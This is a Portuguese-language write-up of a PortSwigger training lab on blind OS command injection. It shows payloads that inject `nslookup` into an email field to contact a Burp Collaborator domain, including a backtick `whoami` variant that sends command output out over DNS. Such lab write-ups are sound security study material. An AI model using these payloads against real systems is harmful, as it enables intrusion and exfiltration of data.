# Lab 04 — Blind OS command injection with out-of-band interaction

**Nível:** Practitioner
**URL:** https://portswigger.net/web-security/os-command-injection/lab-blind-out-of-band
**Categoria:** OS Command Injection

## Objetivo
Provar a execução de comandos via DNS sem output visível, usando `nslookup` para fazer o servidor resolver um domínio do Burp Collaborator.

## Vulnerabilidade
A injeção existe no parâmetro `email` mas não há output visível nem possibilidade de escrita em arquivo. A confirmação se dá de forma out-of-band: o servidor faz uma consulta DNS para um domínio controlado pelo atacante, registrada no Collaborator.

## Passos para resolver
1. Abrir o Burp Collaborator e copiar o subdomínio.
2. Interceptar a requisição do formulário de feedback.
3. Modificar `email` com o payload abaixo.
4. Verificar no Collaborator a chegada de consulta DNS.

## Payload
```
email=test@test.com|| nslookup SEU-COLLABORATOR.oastify.com ||
```

**Variação com backtick para exfiltração:**
```
email=x||nslookup `whoami`.SEU-COLLABORATOR.oastify.com||
```

## Por que funciona
`nslookup` é um utilitário presente na maioria dos sistemas Unix e Windows que resolve nomes DNS. Ao executá-lo com um domínio controlado pelo atacante, o servidor alvo faz uma consulta DNS saindo pela sua interface de rede. Mesmo que a porta 80/443 de saída esteja bloqueada por firewall, consultas DNS (porta 53 UDP) frequentemente são permitidas. O Collaborator registra a interação, confirmando a injeção sem necessidade de output direto.
